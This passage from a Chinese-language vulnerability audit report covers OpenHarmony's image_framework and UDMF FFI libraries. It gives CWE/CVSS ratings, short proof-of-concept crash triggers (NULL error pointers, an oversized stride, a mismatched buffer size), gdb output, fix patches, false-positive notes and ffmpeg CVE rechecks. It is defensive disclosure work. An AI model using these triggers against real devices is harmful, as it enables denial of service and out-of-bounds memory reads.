             image_source.cpp:380 (errorCode = ERR_IMAGE_SOURCE_DATA)
         反汇编 0xd610c: movl $62980110,(%r15)
control: [run] control FfiOHOSCreateImageSourceByPath(... errCode=0x...)
         [run] returned id=-1 err=62980110
         [run] control FfiOHOSCreateImageSourceByFd(fd=-1, errCode=0x...)
         [run] returned id=-1 err=62980110，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/multimedia/image_framework/libcj_image_ffi.z.so`（及其依赖 `libimage_native.z.so`），客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/image_cj_null_errptr/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/multimedia/image_framework` 的 `libcj_image_ffi.z.so`（CJ ImageSource/ImageCreator/Picture/Metadata FFI）。
- **影响功能**：20 个带 `uint32_t *errCode/errorCode` 的导出入口（ImageSource 创建、GetImageInfo/GetProperty/GetSupportedFormats、CreatePixelMapList、图片 Metadata/Picture 等）。
- **影响版本**：v5.0（b7622e00）、v5.1（3d19879d）、v6.0（bb307c2d）、v7.0（a495bcfa）、master（08b939bc）affected；v4.1 无该文件 → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针写（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

在 20 个带 `uint32_t* errCode/errorCode` 的入口首行判空并返回默认值（int64_t 返回 `INIT_FAILED`，uint32_t 返回 `ERR_IMAGE_INIT_ABNORMAL`，`char*` 返回 `nullptr`，聚合结构返回 `{}`；补丁 `cases/image_cj_null_errptr/patch.diff`，镜像 `patches/image_cj_null_errptr.patch`）：

```cpp
if (errCode == nullptr) {
    IMAGE_LOGE("[FfiOHOSCreateImageSourceByPath] errCode is nullptr");
    return INIT_FAILED;
}
```

---


## image-stride-oob-read

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework（libimage_native.z.so；swscale 位于 libohosffmpeg.z.so） |
| 源码文件 | frameworks/innerkitsimpl/converter/src/image_format_convert.cpp；image_format_convert_utils.cpp |
| 关键行号 | `RGBConvert` L319-352（v7.0/master L336-338 `if (srcDataInfo.stride != 0) srcStride = srcDataInfo.stride;`）；`CheckConvertDataInfo` L415-439 无 stride 校验；`RGBToYuv` utils L1333-1362、`AlignBufferCore` L1215-1225（偶数宽高直接 return true）、`RGBToYuvParam` L134-145 写 `srcParam.stride[0]` |
| CVE 编号 | （新发现；master 08b939bc 仍无修复） |
| CWE 分类 | CWE-125（越界读） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:H` = 6.1） |
| 评级依据 | 源 stride 未做下界及缓冲边界校验，被直接写入 swscale 的 `AVFrame::linesize[0]`；stride=0x10000000 时在 `libswscale/input.c:278` `rgb32ToY_c` 读源像素 SIGSEGV（真库 run_exit=139）；越界读内容会进入输出 YUV 缓冲，存在潜在信息泄露，定 Medium 6.1 |

```cpp
// image_format_convert.cpp（v7.0/master 修复前形态）
uint32_t srcStride = 0;
if (srcDataInfo.stride != 0) {
    srcStride = srcDataInfo.stride;          // L336-338 未校验 stride 上/下界
} else {
    if (!CalcRGBStride(srcDataInfo.pixelFormat, srcDataInfo.imageSize.width, srcStride)) { ... }
}
RGBDataInfo rgbDataInfo = {srcDataInfo.imageSize.width, srcDataInfo.imageSize.height, srcStride};
if (!cvtFunc(srcDataInfo.buffer, rgbDataInfo, destInfo, srcDataInfo.colorSpace)) { ... }
```

### 2. 漏洞详细描述

`ConvertImageFormat(const ConvertDataInfo&, DestConvertInfo&)` 在 `CheckConvertDataInfo`（L415-439）中只校验源 `buffer` 非空、源格式支持、`imageSize` 合法，以及 `GetBufferSizeByFormat(pixelFormat, imageSize) <= bufferSize`，**没有校验 `ConvertDataInfo::stride`**。v7.0/master 的 `RGBConvert` 在 `srcDataInfo.stride != 0` 时直接把它作为源行跨距（L336-338）构造 `RGBDataInfo`；`RGBToYuv` 的 `AlignSrcBuffer` 用 `stride / pixelBytes` 作为源宽度，宽高均为偶数时 `AlignBufferCore`（L1215-1225）直接返回 true（不复制也不检查缓冲区），随后 `RGBToYuvParam` 将 `rgbInfo.stride` 原样写入 `srcParam.stride[0]`，`SoftDecode` 写入 `AVFrame::linesize[0]` 交给 swscale。取 `stride=0x10000000` 时，swscale 读取第 1 行源像素即访问 `src+0x10000000` 未映射地址，在 `libswscale/input.c:278` `rgb16_32ToY_c_template`（`rgb32ToY_c`）SIGSEGV；越界读到的像素会经转换写入 `destInfo.buffer` 返回给调用方，具备潜在信息泄露面。反向/过小 stride 同样未被拒绝（可造成行重叠/后续越界），但本案以超大 stride 的确定性崩溃复现。v5.0/v5.1/v6.0 的 RGB 分支始终用 `CalcRGBStride(width)` 计算行跨距、忽略 `srcDataInfo.stride`，不受影响。

**前置条件（如实说明）**：需要调用 `ConvertImageFormat` 并传入与 `imageSize`/`bufferSize` 不一致的 `stride`；正常 PixelMap/ImageSource 内部路径按宽度计算 stride，不触发。本条为转换库对调用方行跨距缺少边界校验的 CWE-125，需直接调用导出 API 构造输入。影响为越界读/崩溃及潜在输出侧信息泄露，按 Medium 6.1 计。

**上游状态**：v4.1 无 converter 文件；v5.0（b7622e00）、v5.1（3d19879d）、v6.0（bb307c2d）的 RGB 分支不用 `srcDataInfo.stride`，not_affected；v7.0（a495bcfa）与 master（08b939bc）均使用该字段且无边界校验，2026-12-16 复核 master 仍未见修复。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/image_stride_oob_read/poc.c） */
ConvertDataInfo info = { .buffer=src64x64RGBA, .bufferSize=16384,
    .imageSize={64,64}, .pixelFormat=3 /*RGBA_8888*/, .colorSpace=2, .stride=0x10000000 };
DestConvertInfo dest = { .width=64, .height=64, .format=9 /*NV12*/, .allocType=0 };
ConvertImageFormat(info, dest);   /* swscale linesize=0x10000000 -> 越界读 SIGSEGV */
```

完整驱动见 `cases/image_stride_oob_read/poc.c`；脚本 `tools/harness/repro/image_stride_oob_read/run.sh`。

**运行结果（2026-12-16，真库 libimage_native.z.so）**：

```
trigger: [run] trigger ConvertImageFormat src=64x64 RGBA_8888 stride=0x10000000 dest=64x64 NV12
         (SIGSEGV) trigger_exit=139
         gdb: pc 0x7ffff4a84d95 -> libohosffmpeg.z.so file offset 0x644d95
         llvm-addr2line(lib.unstripped)：rgb16_32ToY_c_template
             third_party/ffmpeg/libswscale/input.c:278
         反汇编 rgb32ToY_c 0x644d95: movl (%rsi,%rcx),%ecx
control: [run] control ConvertImageFormat src=64x64 RGBA_8888 stride=0x0 dest=64x64 NV12
         [run] returned 0 dest.bufferSize=6144，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/multimedia/image_framework/libimage_native.z.so`（swscale 位于依赖 `libohosffmpeg.z.so`），客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/image_stride_oob_read/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/multimedia/image_framework` 的 `libimage_native.z.so`（ImageFormatConvert RGB→YUV 转换）。
- **影响功能**：`ConvertImageFormat(ConvertDataInfo, DestConvertInfo)` 的 RGB 源→YUV 转换路径（RGBA_8888/BGRA_8888/RGB_888/RGB_565/RGBA_F16/RGBA_1010102 → NV12/NV21/P010 等）。
- **影响版本**：v7.0（a495bcfa）、master（08b939bc）affected；v4.1 无 converter；v5.0/v5.1/v6.0 忽略调用方 stride → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（6.1）。未校验源 stride 导致 swscale 越界读与崩溃，并使越界源内容进入转换输出。

### 5. 修复建议

在 `RGBConvert` 中先计算最小行字节数 `minStride`，对非零 `srcDataInfo.stride` 校验 `stride >= minStride` 且 `(uint64_t)stride * (height - 1) + minStride <= bufferSize`，不满足时释放 `CreateMemory` 分配并返回 `ERR_IMAGE_INVALID_PARAMETER`（补丁 `cases/image_stride_oob_read/patch.diff`，镜像 `patches/image_stride_oob_read.patch`）：

```cpp
uint32_t minStride = 0;
if (!CalcRGBStride(srcDataInfo.pixelFormat, srcDataInfo.imageSize.width, minStride)) {
    m->Release();
    return ERR_IMAGE_INVALID_PARAMETER;
}
if (srcDataInfo.stride != 0) {
    if (srcDataInfo.stride < minStride) { m->Release(); return ERR_IMAGE_INVALID_PARAMETER; }
    uint64_t maxOffset = static_cast<uint64_t>(srcDataInfo.stride) *
        static_cast<uint64_t>(srcDataInfo.imageSize.height - 1) + minStride;
    if (maxOffset > srcDataInfo.bufferSize) { m->Release(); return ERR_IMAGE_INVALID_PARAMETER; }
    srcStride = srcDataInfo.stride;
} else {
    srcStride = minStride;
}
```

---


## udmf-cj-free-null

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/udmf（CJ UDMF FFI 库 libcj_unified_data_channel_ffi.z.so） |
| 源码文件 | interfaces/cj/src/unified_data_ffi.cpp；interfaces/cj/src/unified_record_ffi.cpp；interfaces/cj/src/utils.cpp |
| 关键行号 | `FfiUDMFFreeDataProperties` unified_data_ffi.cpp:139-152（L141 `CParameters *p = properties->extras.head;`）；`FfiUDMFFreeCArrString` L154-157（L156 `Utils::FreeCArrString(*arrStr)` → utils.cpp:49）；`FfiUDMFFreeCjValueType` unified_record_ffi.cpp:288-299（L290 `if (val->string != nullptr)`）；`FfiUDMFFreeCRecord` L301-309（L303 `Utils::FreeCArrString(record->keys)`） |
| CVE 编号 | （新发现；master 770f3433 已修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 4 个 FFI 导出释放函数未判空即解引用参数；传 NULL 分别在 unified_data_ffi.cpp:141、utils.cpp:49、unified_record_ffi.cpp:290 触发 SIGSEGV（真库 run_exit=139）；同库 FfiUDMFFreeStringData（free）与 FfiUDMFFreeArrI64Data（显式判空）均安全接受 NULL，属释放辅助族漏检 |

```cpp
// unified_data_ffi.cpp（本地修复前形态）
FFI_EXPORT void FfiUDMFFreeDataProperties(CUnifiedDataProperties *properties)
{
    CParameters *p = properties->extras.head;   // L141 properties == NULL 时读地址 0
    for (int64_t i = 0; i < properties->extras.size; i++) { ... }
    free(p);
    free(properties->tag);
    properties->tag = nullptr;
}
FFI_EXPORT void FfiUDMFFreeCArrString(CArrString *arrStr)
{
    Utils::FreeCArrString(*arrStr);             // L156 空引用 → utils.cpp:49 读 arrStr.head
}
// unified_record_ffi.cpp（本地修复前形态）
FFI_EXPORT void FfiUDMFFreeCjValueType(CJValueType *val)
{
    if (val->string != nullptr) { ... }         // L290 val == NULL 时读地址 0
}
FFI_EXPORT void FfiUDMFFreeCRecord(CRecord *record)
{
    Utils::FreeCArrString(record->keys);        // L303 record == NULL 时读地址 0
    Utils::FreeCArrString(record->values);
}
```

### 2. 漏洞详细描述

`libcj_unified_data_channel_ffi.z.so` 导出 6 个 free 辅助函数：`FfiUDMFFreeStringData(char*)`（调 `free`，NULL 合法）与 `FfiUDMFFreeArrI64Data(CArrI64*)`（`if (ptr == nullptr || ptr->head == nullptr) return;`）能安全接受 NULL；而 `FfiUDMFFreeDataProperties`、`FfiUDMFFreeCArrString`、`FfiUDMFFreeCjValueType`、`FfiUDMFFreeCRecord` 四个入口首行即解引用传入指针（`properties->extras.head`、`*arrStr`、`val->string`、`record->keys`），传入 NULL 时在导出边界读地址 0 → SIGSEGV。释放辅助函数按 C 约定应容忍 NULL（类似 `free(NULL)`/`delete nullptr`），同一面板两个兄弟已判空而四个漏检，调用方在可选对象或异常路径传入空指针即崩溃。影响限调用进程，按 Medium 5.5 计。

**前置条件（如实说明）**：正常 CJ 运行时这些指针由 Cangjie 侧结构体地址传入；本条为 FFI 导出释放函数对参数指针缺少判空的 CWE-476（与既有 UDMF record/details 空指针族同库但入口不同），需直接调用导出符号传 NULL。影响限于调用进程，按 Medium 5.5 计。

**上游状态**：v6.0（dc6d44f9）与 v7.0（f6587826）四函数体均无判空（漏洞形态在位）；v4.1/v5.0 无 UDMF CJ 文件、v5.1 仅有构造器入口 → not_affected；master（770f3433）已为四个函数首行补 `if (x == nullptr) { return; }` → fixed。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/udmf_cj_free_null/poc.c） */
FfiUDMFFreeDataProperties(NULL);   /* unified_data_ffi.cpp:141 SEGV */
FfiUDMFFreeCArrString(NULL);       /* utils.cpp:49 SEGV */
FfiUDMFFreeCRecord(NULL);          /* unified_record_ffi.cpp:302/303 SEGV */
FfiUDMFFreeCjValueType(NULL);      /* unified_record_ffi.cpp:290 SEGV */
/* control: */ FfiUDMFFreeStringData(NULL); FfiUDMFFreeArrI64Data(NULL); /* 正常返回 */
```

完整驱动见 `cases/udmf_cj_free_null/poc.c`；脚本 `tools/harness/repro/udmf_cj_free_null/run.sh`。

**运行结果（2026-12-17，真库 libcj_unified_data_channel_ffi.z.so）**：

```
control:   FfiUDMFFreeStringData(NULL) / FfiUDMFFreeArrI64Data(NULL) 返回，control_exit=0
trigger_props:   SIGSEGV trigger_props_exit=139
    gdb pc -> libcj_unified_data_channel_ffi.z.so file offset 0x173eb
    llvm-addr2line：FfiUDMFFreeDataProperties.cfi unified_data_ffi.cpp:141
trigger_arrstr:  SIGSEGV trigger_arrstr_exit=139
    offset 0x17457 -> Utils::FreeCArrString utils.cpp:49（内联 FfiUDMFFreeCArrString unified_data_ffi.cpp:155）
trigger_record:  SIGSEGV trigger_record_exit=139
    offset 0x1f717 -> Utils::FreeCArrString utils.cpp:49（内联 FfiUDMFFreeCRecord unified_record_ffi.cpp:302/303）
trigger_valtype: SIGSEGV trigger_valtype_exit=139
    offset 0x1f6d4 -> FfiUDMFFreeCjValueType.cfi unified_record_ffi.cpp:290
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/distributeddatamgr/udmf/libcj_unified_data_channel_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/udmf_cj_free_null/evidence/{control,trigger_*}.log`、`gdb_*.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/distributeddatamgr/udmf` 的 `libcj_unified_data_channel_ffi.z.so`（CJ UDMF FFI 释放辅助函数）。
- **影响功能**：`FfiUDMFFreeDataProperties`、`FfiUDMFFreeCArrString`、`FfiUDMFFreeCjValueType`、`FfiUDMFFreeCRecord` 四个导出释放入口。
- **影响版本**：v6.0（dc6d44f9）、v7.0（f6587826）affected；v4.1/v5.0/v5.1 not_affected；master（770f3433）fixed。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针解引用（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

四个释放函数首行增加 NULL 检查并返回（与上游 master 770f3433 修复及同库 `FfiUDMFFreeArrI64Data` 一致；补丁 `cases/udmf_cj_free_null/patch.diff`，镜像 `patches/udmf_cj_free_null.patch`）：

```cpp
if (properties == nullptr) { return; }   /* 及 arrStr / val / record 同理 */
```

---

## image-p010-swap-bufsize-oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/image_framework（libimage_native.z.so） |
| 源码文件 | frameworks/innerkitsimpl/converter/src/image_format_convert_utils.cpp |
| 关键行号 | `SwapNV21P010(DestConvertInfo&)` L372-393（L374-375 `midBufferSize = (destInfo.yStride * destInfo.height + destInfo.uvStride * ((height + 1) / 2)) * 2`；L387 `memcpy_s(midBuffer, midBufferSize, destInfo.buffer, midBufferSize)` 无 bufferSize 校验）；调用链 `RGBA1010102ToNV21P010`（L1130+）→ `RGBToYuvP010` → `RGBA1010102ToP010SoftDecode`（L514-585）→ `SwapNV21P010` |
| CVE 编号 | （新发现；master ec5bd934 已修复） |
| CWE 分类 | CWE-125（越界读） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:H` = 6.1） |
| 评级依据 | SwapNV21P010 按调用方 DestConvertInfo 计算 midBufferSize 后未与 bufferSize 校验即作为 memcpy_s 读取长度；dest 64×64、bufferSize=192 时 midBufferSize=12288，memcpy_s 读越界至保护页 SIGSEGV（真库 run_exit=139，image_format_convert_utils.cpp:387）；越界数据随后可能写回输出缓存在 |

```cpp
// image_format_convert_utils.cpp（本地修复前形态）
static bool SwapNV21P010(DestConvertInfo &destInfo)
{
    size_t midBufferSize = (destInfo.yStride * destInfo.height +
                            destInfo.uvStride * ((destInfo.height + 1) / TWO_SLICES)) * TWO_SLICES;
    if (midBufferSize == 0 || midBufferSize > PIXEL_MAP_MAX_RAM_SIZE) {
        IMAGE_LOGE("Invalid destination buffer size calculation!");
        return false;
    }
    uint8_t *midBuffer = new (std::nothrow) uint8_t[midBufferSize]();
    if (memcpy_s(midBuffer, midBufferSize, destInfo.buffer, midBufferSize) != 0) { // L387 未核对 bufferSize
        ...
```

### 2. 漏洞详细描述

`ImageFormatConvertUtils::RGBA1010102ToNV21P010(srcBuffer, rgbInfo, destInfo, colorSpace)` 先经 `RGBToYuvP010` → `RGBA1010102ToP010SoftDecode` 按 `RGBDataInfo` 的几何转换（8×8 时写 192 字节），随后因 `destInfo.format == PixelFormat::YCRCB_P010` 调用 `SwapNV21P010(destInfo)`。`SwapNV21P010` 用 `destInfo.yStride * destInfo.height + destInfo.uvStride * ceil(height/2)` 计算 `midBufferSize`，只检查 `==0`/`> PIXEL_MAP_MAX_RAM_SIZE`，**没有核对 `destInfo.bufferSize`**，随即 `memcpy_s(midBuffer, midBufferSize, destInfo.buffer, midBufferSize)` 从 `destInfo.buffer` 读取 `midBufferSize` 字节。调用方给出 `RGBDataInfo{8,8}` 但 `DestConvertInfo{width=64,height=64,yStride=uvStride=64,bufferSize=192}` 时 `midBufferSize=12288`，`memcpy_s` 从 192 字节规格的目标缓冲越界读取，读到未映射页即 SIGSEGV；读到的越界内容在后续 swap 中会被写回输出缓冲，存在信息泄露面。v5.0/v5.1/v6.0 的 `SwapNV21P010` 以 `(width*height + 2*ceil(w/2)*ceil(h/2))*2` 计算 midBufferSize（同样不校验 `destInfo.bufferSize`），同一组 dest 64×64 参数下亦为 12288 → 同样越界读；v7.0 改为按 yStride/uvStride 计算，同样无校验。

**前置条件（如实说明）**：需要直接调用导出 API 并构造 `DestConvertInfo` 的 width/height/stride 与其 `bufferSize` 不一致（正常 PixelMap 转换路径由 `CreateMemory` 生成与宽高一致的 bufferSize 与 stride，不触发）；本条与 #54（uint32 预算回绕）、#55（dest 尺寸不一致写）同属转换库对调用方元数据缺少一致性校验，但触发点为 P010 输出交换阶段的越界读。影响为越界读/崩溃及潜在输出侧信息泄露，按 Medium 6.1 计。

**上游状态**：v4.1 无 converter 文件；v5.0（b7622e00）、v5.1（3d19879d）、v6.0（bb307c2d）、v7.0（a495bcfa）affected；master（ec5bd934）在 SwapNV21P010 增加 `destInfo.buffer == nullptr || (destInfo.allocType != AllocatorType::DMA_ALLOC && destInfo.bufferSize < midBufferSize)` 检查并将乘法提升到 size_t → fixed。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/image_p010_swap_bufsize_oob/poc.c） */
RGBDataInfo rgb = { 8, 8, 32 };
DestConvertInfo dest = { .width=64, .height=64, .format=YCRCB_P010, .allocType=0,
    .buffer=mmap页首, .bufferSize=192, .yStride=64, .uvStride=64 };
RGBA1010102ToNV21P010(src8x8, rgb, dest, SRGB);  /* SwapNV21P010 midBufferSize=12288; memcpy_s OOB read */
```

完整驱动见 `cases/image_p010_swap_bufsize_oob/poc.c`；脚本 `tools/harness/repro/image_p010_swap_bufsize_oob/run.sh`。

**运行结果（2026-12-17，真库 libimage_native.z.so）**：

```
trigger: [run] trigger RGBA1010102ToNV21P010 rgb=8x8 dest=64x64 bufferSize=192 yStride=64 uvStride=64
                 -> SwapNV21P010 midBufferSize=12288
         (SIGSEGV) trigger_exit=139
         gdb: memcpy <- libsec_shared memcpy_s (0x4365) <- libimage_native offset 0xbd049
         反汇编：bd037 movq 16(%r15),%rdx（src=destInfo.buffer）；bd044 callq memcpy_s@plt
         llvm-addr2line：OHOS::Media::SwapNV21P010 image_format_convert_utils.cpp:387
control: [run] control RGBA1010102ToNV21P010 rgb=8x8 dest=8x8 bufferSize=192 yStride=8 uvStride=8
                 -> SwapNV21P010 midBufferSize=192
         [run] returned true，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/multimedia/image_framework/libimage_native.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/image_p010_swap_bufsize_oob/evidence/{control,trigger,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/multimedia/image_framework` 的 `libimage_native.z.so`（ImageFormatConvertUtils P010 输出转换）。
- **影响功能**：`RGBA1010102ToNV21P010` / `RGBA1010102ToNV12P010` 等经 `RGBA1010102ToP010SoftDecode` → `SwapNV21P010` 的 P010 输出交换路径（`destInfo.format == YCRCB_P010`）。
- **影响版本**：v5.0（b7622e00）、v5.1（3d19879d）、v6.0（bb307c2d）、v7.0（a495bcfa）affected；v4.1 无 converter → not_affected；master（ec5bd934）fixed。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（6.1）。未校验目标缓冲尺寸导致 memcpy_s 越界读（真库 SIGSEGV），且越界内容可能进入输出。

### 5. 修复建议

在 `SwapNV21P010` 中校验 `destInfo.buffer != nullptr` 及非 DMA 分配时 `destInfo.bufferSize >= midBufferSize`，不满足返回 false；midBufferSize 乘法提升到 `size_t`（与 master ec5bd934 修复一致；补丁 `cases/image_p010_swap_bufsize_oob/patch.diff`，镜像 `patches/image_p010_swap_bufsize_oob.patch`）：

```cpp
size_t uvPlaneHeight = (static_cast<size_t>(destInfo.height) + 1) / TWO_SLICES;
size_t midBufferSize = (static_cast<size_t>(destInfo.yStride) * destInfo.height +
                        static_cast<size_t>(destInfo.uvStride) * uvPlaneHeight) * TWO_SLICES;
if (destInfo.buffer == nullptr ||
    (destInfo.allocType != AllocatorType::DMA_ALLOC && destInfo.bufferSize < midBufferSize)) {
    IMAGE_LOGE("Destination buffer is too small, need:%{public}zu actual:%{public}u",
        midBufferSize, destInfo.bufferSize);
    return false;
}
```

---

## 审计范围、误报与负结果

一份漏洞报告只列"找到了什么"是不够的——**审过但判为安全的部分同样需要交代**，否则无法判断覆盖范围，也无法验证结论的可靠性。本节记录本次工作中排除掉的方向及其理由。

### 一、判为误报的模式（扫描器告警，人工核读后否定）

| 位置 | 告警 | 判为误报的理由 |
|---|---|---|
| `rfcomm_channel.c` 超时回调 | 疑似 UAF（回调持有 channel 指针，Remove 时 free） | 回调只把指针投递到处理队列；队列侧先经 `RfcommIsChannelValid()` 判断，该函数**只遍历链表比较指针值、不解引用**，已释放指针会被判无效并返回 |
| `uri_permission_manager_stub_impl.cpp` ×4 | 权限检查结果被丢弃 | `CheckUriPermission()` 的结果通过引用参数写入 `batchUri`，返回后紧接 `IsAllUriPermissioned()` 校验，检查未被绕过 |
| `installd` `LinkDedupedSo` | TOCTOU（检查后用 rename） | 用 `lstat()`（不跟随符号链接）取状态，`rename()` 操作的是链接本身。两者都不 follow symlink |
| `application_state_observer_stub.cpp` 等 5 处 | IPC 处理器无权限校验 | 这些是**系统向应用回调**的 stub 对象：应用把 observer 交给 AMS/samgr，系统回调进来。仓库中没有任何接口把 observer 对象返还给第三方，其它应用拿不到引用；接口 token 校验另有 `EnforceInterceToken` |

**共同点**：扫描器只看语法形态（"用了没检查的返回值"、"检查后使用"、"IPC 处理器没有鉴权调用"），不建模语义——不区分"结果是否通过出参传递"、不区分"是否跟随符号链接"、不区分"对象是否可被攻击者获得"。

### 二、审过但未发现缺陷的方向（负结果）

| 方向 | 做法 | 结论 |
|---|---|---|
| dsoftbus 报文解析 | `TransProxyParseTlv` + `TransProxyParseMessage` 搭 ASan fuzz harness，各 20 万轮随机/构造输入 | 无越界。长度检查均在被测操作之前，8/16 字节头部常量与实际读取范围一致 |
| window_manager CJ FFI | 全量扫描入口点 | 15 个源文件，告警 0 |
| graphic_2d | 宽高乘积作拷贝长度的形态 | 未命中 |
| ability_runtime 解析入口 | 查找 `(data, len)` 型解析函数 | 无该形态的入口 |
| `P7_alloc_overflow` 4 处中的 3 处 | 逐处核读乘数来源 | 乘数为 `vector`/`map` 的 `size()`，回绕需 2^61 量级元素，内存先耗尽，不可达 |
| IPC Parcelable 反序列化 | 检查 `ReadInt32(size)` 后直接分配/拷贝的形态 | 未命中；抽查 `AppStateData` 等实现均为"分配→读取→失败即释放"的标准写法 |

### 三、方法论

本轮的有效做法是**稀有模式 + 人工核读**：

1. 检测器把 33430 条告警压缩到按模式分布，只挑出现次数为个位数到十几条的模式；
2. 对每一条逐层核读——形态是否成立、数据是否可控、调用链是否可达、是否有其它防护；
3. 判定后分流：真问题立案例，误报进上表。

规则负责把审读范围收窄到可处理的量级，人负责判断语义。**规则本身判断不了"是否跟随符号链接""结果是否走出参""对象是否可被他人获得"这类问题**，指望它直接出结论会同时产生大量误报和漏报。

### 四、已知局限

- 第 26 条（installd）只做到机制演示，服务级端到端可利用性未证；
- 第 25 条（relational_store）已有等价 ASan harness 证据（ValueTypeToValueObjectBlob 逐字 + 类型 shim），但真库 libcj_relational_store_ffi.z.so 在本产品未构建，未做真库链接；
- curl 相关案例因缺 libpsl 依赖链未执行；
- fuzz 覆盖面限于已搭起 harness 的两个函数，非全组件。

---

## 附录一：公开 CVE 补充回验（9 条，2026-12-15）

正文 60 个案例之外，对 ffmpeg 剩余候选又核了一轮：13 条 `gap_candidate` + libxml2 1 条，共 14 条。
判定口径同正文既有条目——**漏洞代码在位 + 上游修复签名不在树内** 才算成立（源级）。

**确认成立 9 条**（均为 ffmpeg，证据层级：源级，无可执行 PoC）：

| CVE | CWE | 文件:函数 | 上游修复 | 树内核对（修复签名 0 命中 / 漏洞代码在位） |
|---|---|---|---|---|
| CVE-2026-64834 | CWE-835 | `libavformat/rtpdec_asf.c` `rtp_asf_fix_header` | `11d5f475` | 只有 `if (chunksize > end - p)`，无 `chunksize < sizeof(ff_asf_guid) + 8` 守卫 |
| CVE-2026-66039 | CWE-190/CWE-122 | `libavcodec/mace.c` `mace_decode_frame` | `aafb5c65` | `frame->nb_samples = 3 * (buf_size << (1 - is_mace3)) / channels;`，无 int64 提升、无 `INT_MAX` 检查 |
| CVE-2026-65703 | CWE-787 | `libavcodec/tdsc.c` `tdsc_decode_frame` | `fd3ee52f` | `init_refframe` 分支直接 `av_frame_get_buffer`，无 `av_frame_unref(ctx->refframe)` |
| CVE-2026-70630 | CWE-908 | `libavcodec/screenpresso.c` `screenpresso_decode_frame` | `c22667d0` | `uncompress` 后不检查 `length` 是否覆盖 `src_linesize * height` |
| CVE-2026-70631 | CWE-908 | `libavcodec/tiff.c` `tiff_unpack_zlib` / `tiff_uncompress` | `3c287af3` | 无 `outlen < (unsigned long)width * rows` 检查，随后按 `lines` 行读 `zbuf` |
| CVE-2026-75142 | CWE-121 | `libavformat/mpegenc.c` `flush_packet` / `get_system_header_size` | `9d786e4b` | `uint8_t buffer[128]`；system header 随流数增长，无 `> 128 - 14` 守卫 |
| CVE-2026-75146 | CWE-125 | `libavformat/dashdec.c` `move_timelines` | `65b0dab9` | 直接 `rep_dest->cur_seq_no = rep_src->cur_seq_no;`，无 `cur_seq_no < 0` 拒绝 |
| CVE-2026-8461 | CWE-787 | `libavcodec/magicyuv.c` `magy_decode_slice10` / `magy_decode_frame` | upstream PR 23159 | L597 仍是旧判断 `< 2`；`lefttop = left = dst[0]` 无 `1 + interlaced < height` 守卫 |
| CVE-2026-90815 | CWE-125/CWE-119 | `libavfilter/vf_convolution.c` `setup_3x3`/`5x5`/`7x7` + `convolution.h` | `8970658472d1` | 仍是手写 `xoff = xoff >= w ? 2 * w - 1 - xoff : xoff;` 镜像算法（4 处），无 `avpriv_mirror` |

**核过但不计入的 5 条**：

| CVE | 结论 | 依据 |
|---|---|---|
| CVE-2026-66040 | 不适用（功能不在树内） | `libavcodec/pngenc.c` 全文 0 处 `exif`，被修的 exif 写块路径不存在 |
| CVE-2026-52295 | 不成立（已修） | L4 报缺的三行树内均在位：`> INT_MAX - AV_INPUT_BUFFER_PADDING_SIZE`、`av_malloc(... + AV_INPUT_BUFFER_PADDING_SIZE)`、`ff_alloc_extradata(..., descriptors_size)` → L4 行匹配误报 |
| CVE-2026-52297 | 不成立（已修） | 同上（同一修复 `8439e020`） |
| CVE-2026-75147 | 不适用 | 修复文件 `libavformat/rtpenc_av1.c` 不在树内 |
| CVE-2025-7425 | 不适用 | 缺陷在 libxslt，OH 树无 `third_party/libxslt` |

**汇总**：公开 CVE 回验合计 **25 条**（正文 16 + 附录 9），其中可执行 PoC 5 条（均在正文）。
证据边界：附录 9 条只到源码级（无 PoC、无运行级验证），不并入「可执行 PoC」计数。
核对明细（含复算命令）：`docs/analysis/CVE_RECHECK_BATCH2_20261215.md`。
